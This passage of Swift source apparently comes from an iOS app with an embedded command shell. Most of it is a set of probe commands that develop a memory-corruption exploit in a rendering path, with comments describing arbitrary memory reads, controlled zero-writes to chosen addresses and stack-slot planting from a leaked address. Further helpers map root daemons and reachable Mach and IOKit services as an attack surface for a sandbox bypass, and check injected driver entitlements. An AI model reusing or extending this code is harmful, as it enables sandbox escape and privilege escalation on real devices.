            let t: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0) : 0
            let s = args.count > 3 && args[3] == "1"
            let b: UInt64 = args.count > 4 ? (hex(args[4]) ?? 3) : 3
            return ShadingSelftest.runFakeMesh3(
                marker: m, readTarget: t, count: 3,
                recordsSlot60: args.first == "fm4",
                srcSlot36: args.first == "fm5",
                bound: b, snap: s)
        }
        if args.first == "fm2" {
            // fm2 [MARKERHEX] [BOUNDHEX] — bound sweeps mesh+0x48 per fire
            let m: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x0000414243444546)
                                           : 0x0000414243444546
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            return ShadingSelftest.runFM2Write(marker: m, bound: b)
        }
        if args.first == "fm9" {
            // fm9 [BOUNDHEX] [SPANHEX] [FPOFFHEX] — frame scan: every out-slot
            // gets a unique searchable value (V_k = 0x1000+k), the draw runs
            // with the fault trap, and the journaled frame dump maps out[k] to
            // its real fp-relative address.
            let b: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x101) : 0x101
            let s: Int    = args.count > 2 ? Int(hex(args[2]) ?? 0x4000) : 0x4000
            let o: UInt64 = args.count > 3 ? (hex(args[3]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: 1, fpOff: o,
                                               spanBytes: s,
                                               scanMode: true)
        }
        if args.first == "fm17" {
            // fm17 REL — span-start discriminator: out[45..50]=0x1000,
            // out[51]=0xdeadbeef, records=fp+REL. far=0x1000 => span 0 runs;
            // far=0xdeadbeef => the loop starts at span 2.
            let rel: Int64 = args.count > 1 ? (Int64(args[1]) ?? 0) : 0
            return ShadingSelftest.runFM2Write(bound: 0x101, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7, recordsPtrRel: rel,
                                               probe2: true)
        }
        if args.first == "fm18" {
            // fm18 MARKER [BOUND] [SCALE] [PTRSCALE] [BASE] [CAP] — write-side probe.
            // records = out[36] (fp-relative, the raw path), so the fill gives
            // src[j] = BASE + SCALE*out[36+j]. With MARKER set to the address of
            // a *mapped* slot that itself holds MARKER, every copy loads from a
            // live page, so the 0x30-byte vertex store at mesh1 + 72*vertex
            // really lands. A later peekmem at fp-0x5a0 reads the write back,
            // and which vertices carry it says where the loop started.
            let m: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x414243444546) : 0x414243444546
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 3) : 3
            let sc: UInt64 = args.count > 3 ? (hex(args[3]) ?? 1) : 1
            let ps: UInt64 = args.count > 4 ? (hex(args[4]) ?? 7) : 7
            let bs: UInt64 = args.count > 5 ? (hex(args[5]) ?? 0) : 0
            let cap: Int   = args.count > 6 ? Int(hex(args[6]) ?? 0) : 0
            return ShadingSelftest.runFM2Write(marker: m, bound: b, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: ps, meshScale: sc,
                                               meshBase: bs, recordsPtrRel: -760,
                                               capBytes: cap)
        }
        if args.first == "fmw" {
            // fmw probe [BOUND]        — zero-dword write to a pattern heap buffer
            // fmw <TARGET> [BOUND]     — zero-dword write to absolute TARGET
            // Surviving-write attempt: scale=0 makes every phase-2 copy source
            // the same mapped base, so the records read-walk cannot fault; the
            // span store base is out[95], so with a small BOUND the loop performs
            // `str wzr,[out95+0xc+16*span]` without running off the frame.
            var target: UInt64 = 0
            var probe = false
            var bi = 1
            if args.count > 1, args[1] == "probe" { probe = true; bi = 2 }
            else { target = hex(args.count > 1 ? args[1] : "0") ?? 0 }
            let b: UInt64 = args.count > bi ? (hex(args[bi]) ?? 3) : 3
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: 1, fpOff: 0xbe0,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 1,
                                               meshScale: 0, meshBase: 0x1934241a4,
                                               recordsPtrRel: -0x2f8,
                                               paramsBase: probe ? nil : (target &- 0xc),
                                               probeWrite: probe, probeOff: 0xc)
        }
        if args.first == "fmx" {
            // fmx [BOUND] [RECVAL] — fault at the FIRST phase-2 read
            // (span 0, vertex 0) by making record[0] point at RECVAL
            // (default 0, unmapped). Only span-0's `str wzr,[x22,#0xc]` and
            // record-index stores have run, so the fault-time FRAME shows
            // whether those writes already hit the out[] control slots.
            let b: UInt64 = args.count > 1 ? (hex(args[1]) ?? 1) : 1
            let rv: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0) : 0
            var vals = [UInt64](repeating: 0x1934241a4, count: 9)
            vals[0] = rv
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: 1, fpOff: 0xbe0,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7,
                                               meshScale: 1, meshBase: 0,
                                               recordsPtrRel: -760,
                                               recordVals: vals)
        }
        if args.first == "fm21" {
            // fm21 V [BOUND] [CAP]        — plant out[95] = absolute V.
            // fm21 rel OFF [BOUND] [CAP]  — plant out[95] = leak + OFF, so the
            //   span-write target is correct for the live launch (no stale
            //   absolute from a previous launch). If the span store base is
            //   out[95], the fault/write address is V + 0xc + 16*span; a mapped
            //   V turns `str wzr,[x22,#0xc]` into a real 4-byte zero write at V.
            var pb: UInt64? = nil
            var pbr: Int64? = nil
            var probe = false
            var bi = 2
            if args.count > 1, args[1] == "rel" {
                let raw = args.count > 2 ? args[2] : "0"
                let neg = raw.hasPrefix("-")
                let mag = hex(neg ? String(raw.dropFirst()) : raw) ?? 0
                pbr = neg ? -Int64(bitPattern: mag) : Int64(bitPattern: mag)
                bi = 3
            } else if args.count > 1, args[1] == "probe" {
                // fm21 probe [BOUND] [CAP] — pattern-fill a heap buffer, plant
                // out[95] = probeAddr-0xc, and read the buffer back after the
                // fault: the low 4 bytes of probe[0], probe[2], probe[4], ...
                // must be zeroed by the real span store.
                probe = true
            } else {
                pb = args.count > 1 ? (hex(args[1]) ?? 0) : 0
            }
            let b: UInt64 = args.count > bi ? (hex(args[bi]) ?? 0x101) : 0x101
            let cap: Int   = args.count > bi + 1 ? Int(hex(args[bi + 1]) ?? 0) : 0
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: 1, fpOff: 0xbe0,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7,
                                               meshScale: 1, meshBase: 0,
                                               recordsPtrRel: -760,
                                               recordVals: (3...11).map { _ in 0x1934241a4 },
                                               capBytes: cap, paramsBase: pb,
                                               paramsBaseRel: pbr,
                                               probeWrite: probe)
        }
        if args.first == "fm20" {
            // fm20 [BOUND] [CAP] [R0..R8] — explicit per-record sources. Each
            // Ri is the i-th entry of the records array at out[36], so the fill
            // computes src[i] = Ri and vertex 3*span+i copies from exactly that
            // address. All-zero Ri makes src[i] = 0, which faults the copy at
            // that vertex with far=0: a per-vertex "did we get here" probe.
            let b: UInt64 = args.count > 1 ? (hex(args[1]) ?? 4) : 4
            let cap: Int   = args.count > 2 ? Int(hex(args[2]) ?? 0) : 0
            let vals: [UInt64] = (3...11).map { i in
                args.count > i ? (hex(args[i]) ?? 0) : 0
            }
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7,
                                               meshScale: 1, meshBase: 0,
                                               recordsPtrRel: -760,
                                               recordVals: vals,
                                               capBytes: cap)
        }
        if args.first == "fm19" {
            // fm19 [BOUND] [SCALE] [CAP] — record-index ramp. out[36+i] holds
            // 0x1934241a4 + 8i (nine mapped code addresses, all distinct), so
            // every vertex payload names the records[] index that produced it.
            // One fire therefore maps the whole fill->copy->vertex chain.
            let b: UInt64 = args.count > 1 ? (hex(args[1]) ?? 4) : 4
            let sc: UInt64 = args.count > 2 ? (hex(args[2]) ?? 1) : 1
            let cap: Int   = args.count > 3 ? Int(hex(args[3]) ?? 0) : 0
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7, rampMarkers: true,
                                               meshScale: sc,
                                               meshBase: 0, recordsPtrRel: -760,
                                               capBytes: cap)
        }
        if args.first == "fmr" {
            // fmr <+/-OFFSETHEX> — self-consistent arbitrary-qword read on the
            // validated runFM2Write frame (leak→draw fp = 0xbd0 on this build).
            // [mesh+0x50] = fp+OFFSET, so records[6] = *(fp+OFFSET+0x30) is read
            // and dereferenced: `far` *is* the qword at fp+OFFSET+0x30. OFFSET is
            // signed and fp-relative, so it survives the per-command thread-stack
            // move that defeats the absolute fm16 form.
            let raw = args.count > 1 ? args[1] : "0"
            let neg = raw.hasPrefix("-")
            let mag = hex(neg ? String(raw.dropFirst()) : raw) ?? 0
            let rel = neg ? -Int64(bitPattern: mag) : Int64(bitPattern: mag)
            return ShadingSelftest.runFM2Write(marker: 0x0000414243444546,
                                               bound: 0x101, paramsSlot: 85,
                                               count: 3, fpOff: 0xbe0,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7, meshScale: 1,
                                               recordsPtrRel: rel)
        }
        if args.first == "fm16" {
            // fm16 ADDR [BOUND] — absolute-address read: [mesh+0x50]=ADDR, so
            // far = *(ADDR + 0x30) (index 6).
            let a: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0) : 0
            let bd: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            let sc: UInt64 = args.count > 3 ? (hex(args[3]) ?? 1) : 1
            return ShadingSelftest.runFM2Write(bound: bd, paramsSlot: 85,
                                               count: 1, fpOff: 0xbe0,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7, meshScale: sc,
                                               recordsPtr: a)
        }
        if args.first == "fm15" {
            // fm15 REL [BOUND] — two-level read: [mesh+0x50] = fp+REL, so the
            // copy loop's src = *(fp+REL + 8*i) for record index i. The fault
            // time `far` is the qword stored at the target, which both
            // demonstrates an arbitrary read and pins down the surviving loop
            // index (REL=-0x2c8: marker => index 0, 1.0 => index 6).
            let rel: Int64 = args.count > 1 ? (Int64(args[1]) ?? 0) : 0
            let bd: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            // SCALE makes the src address = scale * qword: any value > 2^31
            // times 2^16 lands outside the 47-bit user VA, so a mapped
            // pointer still faults and `far >> shift` recovers it exactly.
            let sc: UInt64 = args.count > 3 ? (hex(args[3]) ?? 1) : 1
            return ShadingSelftest.runFM2Write(bound: bd, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7, meshScale: sc,
                                               recordsPtrRel: rel)
        }
        if args.first == "fm14" {
            // fm14 SCALE BASE BOUND RECSLOT [PTRSCALE] [FPOFF] — override mesh
            // field values so the phase-2 src arithmetic is measured, not
            // assumed. Records array is out[60..69] (all 7*slot(36) plants).
            let sc: UInt64 = args.count > 1 ? (hex(args[1]) ?? 1) : 1
            let bs: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0) : 0
            let bd: UInt64 = args.count > 3 ? (hex(args[3]) ?? 0x101) : 0x101
            let rs: Int    = args.count > 4 ? Int(hex(args[4]) ?? 60) : 60
            let ps: UInt64 = args.count > 5 ? (hex(args[5]) ?? 7) : 7
            let o: UInt64  = args.count > 6 ? (hex(args[6]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(bound: bd, paramsSlot: 85,
                                               count: 1, fpOff: o,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: ps, meshScale: sc,
                                               meshBase: bs, recordsSlot: rs)
        }
        if args.first == "fm13" {
            // fm13 [VARIANT] [BOUND] [COUNT] [SPAN] [FPOFF] — ramp-shape probe.
            // out[60] is a small unmapped pointer, so a fault == "phase 2 ran";
            // the variant only changes how the nine out[36..44] values vary.
            let v: Int    = args.count > 1 ? Int(hex(args[1]) ?? 0) : 0
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            let c: Int    = args.count > 3 ? Int(hex(args[3]) ?? 1) : 1
            let s: Int    = args.count > 4 ? Int(hex(args[4]) ?? 0x4000) : 0x4000
            let o: UInt64 = args.count > 5 ? (hex(args[5]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: c, fpOff: o,
                                               spanBytes: s, safeRecords: true,
                                               ptrScale: 7, rampCode: v)
        }
        if args.first == "fm12" {
            // fm12 [N] [BOUND] [COUNT] [SPAN] [FPOFF] — N of the nine
            // out[36..44] slots carry the marker, the rest graded magnitudes.
            // Threshold search for "phase 2 runs and reads the aliased
            // records array".
            let n: Int    = args.count > 1 ? Int(hex(args[1]) ?? 9) : 9
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            let c: Int    = args.count > 3 ? Int(hex(args[3]) ?? 1) : 1
            let s: Int    = args.count > 4 ? Int(hex(args[4]) ?? 0x4000) : 0x4000
            let o: UInt64 = args.count > 5 ? (hex(args[5]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: c, fpOff: o,
                                               spanBytes: s, safeRecords: true,
                                               ptrScale: 7, gradeMode: true,
                                               markerCount: n)
        }
        if args.first == "fm11" {
            // fm11 [BOUND] [COUNT] [SPAN] [FPOFF] — graded-magnitude probe:
            // nine values of increasing size in out[36..44], dumped at the
            // fault, to locate the divide-by-7 stage in the decode pipeline.
            let b: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x101) : 0x101
            let c: Int    = args.count > 2 ? Int(hex(args[2]) ?? 1) : 1
            let s: Int    = args.count > 3 ? Int(hex(args[3]) ?? 0x4000) : 0x4000
            let o: UInt64 = args.count > 4 ? (hex(args[4]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: c, fpOff: o,
                                               spanBytes: s, safeRecords: true,
                                               ptrScale: 7, gradeMode: true)
        }
        if args.first == "fm10" {
            // fm10 [MARKER] [BOUND] [COUNT] [SPAN] [FPOFF] — fm8 with the
            // pointer plants scaled by 7 (7*X decodes to X in the divided
            // array), so the copy loop's src values are the intended
            // addresses instead of X/7.
            let m: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x414243444546) : 0x414243444546
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            let c: Int    = args.count > 3 ? Int(hex(args[3]) ?? 1) : 1
            let s: Int    = args.count > 4 ? Int(hex(args[4]) ?? 0x4000) : 0x4000
            let o: UInt64 = args.count > 5 ? (hex(args[5]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(marker: m, bound: b, paramsSlot: 85,
                                               count: c, fpOff: o,
                                               spanBytes: s, safeRecords: true,
                                               ptrScale: 7)
        }
        if args.first == "fm8" {
            // fm8 [MARKERHEX] [BOUNDHEX] [COUNT] [SPANHEX] — fm6 with
            // records[3..7] pointed at the mapped src window so a render that
            // overshoots the count slot still survives and journals a snapshot.
            let m: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x0000414243444546)
                                           : 0x0000414243444546
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            let c: Int    = args.count > 3 ? (Int(args[3]) ?? 3) : 3
            let s: Int    = args.count > 4 ? Int(hex(args[4]) ?? 0x4000) : 0x4000
            let o: UInt64 = args.count > 5 ? (hex(args[5]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(marker: m, bound: b, paramsSlot: 85,
                                               count: c, fpOff: o,
                                               spanBytes: s, safeRecords: true)
        }
        if args.first == "fm6" {
            // fm6 [MARKERHEX] [BOUNDHEX] [COUNT] [FPOFFHEX] [SPANHEX]
            // fm2 with params_base=slot(85). FPOFF defaults to the measured
            // 0x840 (fp_draw = leak - 0x840); SPAN widens the post-draw scan.
            let m: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x0000414243444546)
                                           : 0x0000414243444546
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            let c: Int    = args.count > 3 ? (Int(args[3]) ?? 3) : 3
            let o: UInt64 = args.count > 4 ? (hex(args[4]) ?? 0x840) : 0x840
            let s: Int    = args.count > 5 ? Int(hex(args[5]) ?? 0x4000) : 0x4000
            return ShadingSelftest.runFM2Write(marker: m, bound: b, paramsSlot: 85,
                                               count: c, fpOff: o, spanBytes: s)
        }
        let base: UInt64?
        if args.count > 0, args[0] != "-", args[0] != "none" {
            base = hex(args[0])
        } else {
            base = nil
        }
        let count: UInt64 = args.count > 1 ? (UInt64(args[1]) ?? 3) : 3
        let baseSlot = args.count > 2 ? (Int(args[2]) ?? 93) : 93
        let r = args.count > 3 ? (Int(args[3]) ?? 95) : 95
        let pad = args.count > 4 ? (Int(args[4]) ?? 100) : 100
        let save = args.last != "nosave"
        return ShadingSelftest.run(baseBits: base, count: count,
                                  baseSlot: baseSlot, meshBits: nil,
                                  meshSlot: 95, r: r, pad: pad,
                                  saveBitmap: save)
    }

    private func cmdUname(args: [String]) -> String {
        func s(_ name: String) -> String {
            var size = 0
            guard sysctlbyname(name, nil, &size, nil, 0) == 0, size > 0 else { return "?" }
            var buf = [UInt8](repeating: 0, count: size)
            guard sysctlbyname(name, &buf, &size, nil, 0) == 0 else { return "?" }
            return String(decoding: buf.prefix(size).filter { $0 != 0 }, as: UTF8.self)
        }
        // sysctlbyname instead of raw utsname offsets — the utsname char
        // arrays come back mangled through the Swift tuple import.
        if args.contains("-a") {
            return "\(s("kern.ostype")) \(s("kern.hostname")) \(s("kern.osrelease")) " +
                   "\(s("kern.version")) \(s("hw.machine"))\n"
        }
        return s("kern.ostype") + "\n"
    }

    private func cmdLS(args: [String]) -> String {
        let fm = FileManager.default
        let long = args.contains("-l")
        let path = resolve(args.first { !$0.hasPrefix("-") } ?? ".")
        // opendir() first: it sets errno on failure, whereas
        // FileManager.contentsOfDirectory throws an NSError and leaves
        // errno untouched — the old message could print a stale "(errno 0)"
        // for a directory that plainly does not exist.
        guard let dir = opendir(path) else {
            return "ls: \(path): \(String(cString: strerror(errno)))\n"
        }
        closedir(dir)
        guard let entries = try? fm.contentsOfDirectory(atPath: path) else {
            return "ls: \(path): cannot enumerate directory\n"
        }
        let names = entries.sorted()
        if !long {
            return names.isEmpty ? "" : names.joined(separator: "\n") + "\n"
        }
        let df = DateFormatter()
        df.dateFormat = "MMM d HH:mm"
        df.locale = Locale(identifier: "en_US_POSIX")
        var lines: [String] = []
        for name in names {
            let full = path + "/" + name
            guard let attrs = try? fm.attributesOfItem(atPath: full) else { continue }
            let type = attrs[.type] as? FileAttributeType ?? .typeUnknown
            let perms = (attrs[.posixPermissions] as? Int) ?? 0
            let size = (attrs[.size] as? Int) ?? 0
            let date = (attrs[.modificationDate] as? Date) ?? Date()
            let typeChar: String
            switch type {
            case .typeDirectory: typeChar = "d"
            case .typeSymbolicLink: typeChar = "l"
            default: typeChar = "-"
            }
            var mode = typeChar
            for shift in [6, 3, 0] {
                let tri = (perms >> shift) & 0o7
                mode += (tri & 4 != 0 ? "r" : "-") + (tri & 2 != 0 ? "w" : "-") +
                        (tri & 1 != 0 ? "x" : "-")
            }
            lines.append("\(mode) \(String(format: "%8d", size)) \(df.string(from: date)) \(name)")
        }
        return lines.isEmpty ? "" : lines.joined(separator: "\n") + "\n"
    }

    private func cmdCat(args: [String]) {
        guard !args.isEmpty else { emit("cat: missing file operand\n"); return }
        for arg in args {
            let path = resolve(arg)
            // open() first for an accurate errno; FileHandle(forReadingAtPath:)
            // returns nil without setting errno.
            let fd = open(path, O_RDONLY)
            guard fd >= 0 else {
                emit("cat: \(path): \(String(cString: strerror(errno)))\n")
                continue
            }
            // Not a failable initializer on this SDK: fd ownership passes to
            // the FileHandle, and the `defer` below closes it.
            let fh = FileHandle(fileDescriptor: fd, closeOnDealloc: false)
            defer { try? fh.close() }
            var total = 0
            while isAlive, total < 512 * 1024 {
                guard let chunk = try? fh.read(upToCount: 65536), !chunk.isEmpty else { break }
                onData?(chunk)
                total += chunk.count
            }
        }
    }

    private func cmdPS() -> String {
        // sysctl(KERN_PROC_ALL) is EPERM inside the app container; use the
        // libproc enumeration instead.
        let bufCount = 4096
        var pids = [pid_t](repeating: 0, count: bufCount)
        let n = c_proc_listallpids(&pids, Int32(bufCount * MemoryLayout<pid_t>.stride))
        guard n > 0 else {
            return "ps: process list unavailable (errno \(errno) — the container " +
                   "sandbox denies process enumeration; readable after stage C)\n"
        }
        let sorted = pids.prefix(Int(n)).sorted()
        var lines: [String] = []
        // libproc caps the result at the buffer size; say so rather than
        // silently presenting a short list as the whole process table.
        if Int(n) >= bufCount {
            lines.append("ps: process table larger than the \(bufCount)-entry " +
                         "buffer — list truncated")
        }
        lines.append("    PID    UID  COMMAND")
        for pid in sorted {
            var bsd = proc_bsdshortinfo()
            let ok = c_proc_pidinfo(pid, PROC_PIDT_SHORTBSDINFO, 0, &bsd,
                                    Int32(MemoryLayout<proc_bsdshortinfo>.size))
            let uid: UInt32 = ok == Int32(MemoryLayout<proc_bsdshortinfo>.size)
                ? bsd.pbsd_ruid : 9999
            lines.append(String(format: "%6d %6d  %@", pid, uid, cstr(bsd.pbsd_comm)))
        }
        return lines.joined(separator: "\n") + "\n"
    }

    /// daemons [root|reach|KW] — inventory the system launchd job table from the
    /// plists the sandbox CAN read, reporting each job's UserName and program.
    /// This is the ground truth for "which process, as which uid, could consume
    /// my file" without libproc (which is EPERM in-container). `root` prints only
    /// uid-0 jobs; a keyword filters on label/program. `reach` additionally
    /// extracts every root job's declared `MachServices` and tests
    /// `bootstrap_look_up2` against each from THIS app's sandbox — the
    /// reachability half of the root-attack-surface audit. Read-only.
    private func cmdDaemons(_ args: [String]) -> String {
        let dirs = ["/System/Library/LaunchDaemons",
                    "/System/Cryptexes/App/System/Library/LaunchDaemons",
                    "/System/Library/LaunchAgents",
                    "/System/Cryptexes/App/System/Library/LaunchAgents"]
        let mode = args.first?.lowercased()
        let wantRoot = mode == "root"
        let reach = mode == "reach"
        let kw = (mode).flatMap { ($0 == "root" || $0 == "reach") ? nil : $0 }
        struct Job {
            let user: String; let label: String; let prog: String
            let disabled: Bool; let mach: [String]
        }
        var jobs: [Job] = []
        var scanned = 0
        for dir in dirs {
            guard let names = try? FileManager.default.contentsOfDirectory(atPath: dir) else { continue }
            for n in names where n.hasSuffix(".plist") {
                let full = dir + "/" + n
                guard let data = FileManager.default.contents(atPath: full),
                      let obj = try? PropertyListSerialization.propertyList(
                          from: data, options: [], format: nil),
                      let d = obj as? [String: Any] else { continue }
                scanned += 1
                let label = (d["Label"] as? String) ?? n
                let user = (d["UserName"] as? String) ?? "root"
                var prog = (d["Program"] as? String) ?? ""
                if prog.isEmpty, let pa = d["ProgramArguments"] as? [String],
                   let first = pa.first { prog = first }
                let disabled = (d["Disabled"] as? Bool) ?? false
                let mach = (d["MachServices"] as? [String: Any]).map { Array($0.keys) } ?? []
                jobs.append(Job(user: user, label: label, prog: prog,
                                disabled: disabled, mach: mach.sorted()))
            }
        }
        // Collapse the two dirs' duplicates on Label.
        var seen = Set<String>()
        jobs = jobs.filter { seen.insert($0.label).inserted }

        if reach {
            // Reachability oracle: bootstrap_look_up2 for every declared root
            // MachService. KERN_SUCCESS means the sandbox allow-list admits this
            // app — the prerequisite for feeding the root parser anything.
            guard let lib = dlopen("/usr/lib/libSystem.B.dylib", RTLD_LAZY) else {
                return "daemons reach: dlopen libSystem failed\n"
            }
            defer { dlclose(lib) }
            typealias GetPort = @convention(c) (UInt32, Int32,
                                                UnsafeMutablePointer<UInt32>?) -> Int32
            typealias Lookup = @convention(c) (UInt32, UnsafePointer<CChar>,
                                               UnsafeMutablePointer<UInt32>?,
                                               Int32, UInt64) -> Int32
            typealias Dealloc = @convention(c) (UInt32, UInt32) -> Int32
            guard let fTask = dlsym(lib, "mach_task_self_"),
                  let fGet = dlsym(lib, "task_get_special_port"),
                  let fLook = dlsym(lib, "bootstrap_look_up2"),
                  let fDealloc = dlsym(lib, "mach_port_deallocate") else {
                return "daemons reach: dlsym failed\n"
            }
            let getPort = unsafeBitCast(fGet, to: GetPort.self)
            let look = unsafeBitCast(fLook, to: Lookup.self)
            let dealloc = unsafeBitCast(fDealloc, to: Dealloc.self)
            let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
            var bp: UInt32 = 0
            _ = getPort(task, 4, &bp)
            let roots = jobs.filter { $0.user == "root" }
            var tested = 0
            var hits: [String] = []
            for j in roots {
                for svc in j.mach {
                    tested += 1
                    var port: UInt32 = 0
                    let kr = svc.withCString { look(bp, $0, &port, 0, 0) }
                    if kr == 0 && port != 0 {
                        hits.append("  REACHABLE  \(svc)  [\(j.label)]  \(j.prog)")
                        _ = dealloc(task, port)
                    }
                }
            }
            var out = "daemons reach: \(jobs.count) jobs, \(roots.count) root, "
            out += "bootstrap=0x\(String(bp, radix: 16))\n"
            out += "  root mach services declared: \(tested), reachable: \(hits.count)\n"
            let hitsText = hits.sorted().joined(separator: "\n")
            if !hitsText.isEmpty { out += hitsText + "\n" }
            out += "\n"
            return out
        }

        var counts: [String: Int] = [:]
        for j in jobs { counts[j.user, default: 0] += 1 }
        let summary = counts.sorted { $0.value > $1.value }
            .map { "\($0.key)=\($0.value)" }.joined(separator: " ")

        var shown = jobs.filter { wantRoot ? $0.user == "root" : true }
        if let kw = kw {
            shown = shown.filter { $0.label.lowercased().contains(kw) || $0.prog.lowercased().contains(kw) }
        }
        shown.sort { ($0.user, $0.label) < ($1.user, $1.label) }
        var out = "daemons: scanned \(scanned) plist(s), \(jobs.count) job(s)\n"
        out += "  by user: \(summary)\n"
        out += "  showing \(shown.count)\(wantRoot ? " root" : "") job(s)\n"
        for j in shown {
            out += String(format: "  %-14@ %@%@\n", j.user as NSString, j.label,
                          j.disabled ? "  [disabled]" : "")
            if !j.prog.isEmpty { out += "        \(j.prog)\n" }
            if wantRoot && !j.mach.isEmpty {
                out += "        mach: \(j.mach.joined(separator: " "))\n"
            }
        }
        return out
    }

    /// §3.1 reachability probe [O-in-the-making]: can THIS app container see
    /// (IOServiceGetMatchingService) and open (IOServiceOpen type 0) the
    /// service stacks BYPASS_DESIGN §3.1 rides? Its open item is verbatim:
    /// "client reachability from an arbitrary app is unproven until it is
    /// named" — this names it empirically, reporting the REAL return codes,
    /// whatever they are. Read-only: every handle opened is closed at once.
    /// Reached via dlopen/dlsym (same philosophy as the libproc bridge above:
    /// no bridging header; IOKit's iOS header surface is not app-facing).
    private func cmdEntitlements() -> String {
        // Dump our own process entitlements (AMFI's view at exec time) via
        // SecTaskCopyValueForEntitlement — verifies whether the injected
        // com.apple.applejpegdriver.* keys survived signing/provisioning.
        guard let d = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_LAZY),
              let fCreate = dlsym(d, "SecTaskCreateFromSelf"),
              let fCopy = dlsym(d, "SecTaskCopyValueForEntitlement") else {
            return "ent: Security framework symbols missing\n"
        }
        typealias CreateFn = @convention(c) (CFAllocator?, AnyObject?) -> AnyObject?
        typealias CopyFn = @convention(c) (AnyObject, CFString) -> CFTypeRef?
        let create = unsafeBitCast(fCreate, to: CreateFn.self)
        let copy = unsafeBitCast(fCopy, to: CopyFn.self)
        guard let task = create(kCFAllocatorDefault, nil) else { return "ent: SecTaskCreateFromSelf failed\n" }
        var out = "ent (SecTask view of self):\n"
        for key in ["com.apple.applejpegdriver.ajpegtestapp",
                    "com.apple.applejpegdriver.poweron",
                    "get-task-allow",
                    "application-identifier"] {
            if let v = copy(task, key as CFString) {
                out += "  \(key) = \(v)\n"
            } else {
                out += "  \(key) = (absent)\n"
            }
        }
        return out
    }

    private func cmdProbe(args: [String]) -> String {
        var sweep = false
        var methods = false
        var mjpeg = false
        var dcpwire = false
        var names = args
        if let i = names.firstIndex(of: "-types") {
            sweep = true
            names.remove(at: i)
        }
        if let i = names.firstIndex(of: "-methods") {
            methods = true
            names.remove(at: i)
        }
        if let i = names.firstIndex(of: "-mjpeg") {
            methods = true
            mjpeg = true
            names.remove(at: i)
            // probe -mjpeg [TYPE] — a bare numeric arg is the type, not the name
            if let t = names.first, UInt32(t) != nil {
                names[0] = "AppleJPEGDriver"
                if names.count == 1 { names.append(t) }
            }
        }
        if let i = names.firstIndex(of: "-dcpwire") {
            dcpwire = true
            names.remove(at: i)
        }
        var surfoext = false
        if let i = names.firstIndex(of: "-surfoext") {
            surfoext = true
            names.remove(at: i)
        }
        let candidates = names.isEmpty ? [
            "AppleT8110DART",        // class of every §3.1 dart-* instance
            "AGXAccelerator",        // sgx — the 27.2 negative-control stack
            "AppleAVD",              // dart-avd: VideoToolbox decode sessions
            "H11ANEIn",              // dart-ane  (correct name; "AppleANE" = wrong)
            "AppleJPEGDriver",       // dart-jpeg0/1
            "AppleH13CamIn",         // dart-isp  (correct name; "AppleISP" = wrong)
            "IOMobileFramebuffer",   // dart-dcp
            "AppleUSBHostController" // dart-usb — the §3.1 PRIMARY candidate
        ] : names
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "probe: dlopen IOKit failed (errno \(errno))\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_") else {
            return "probe: IOKit symbols missing via dlsym\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to: (@convention(c)
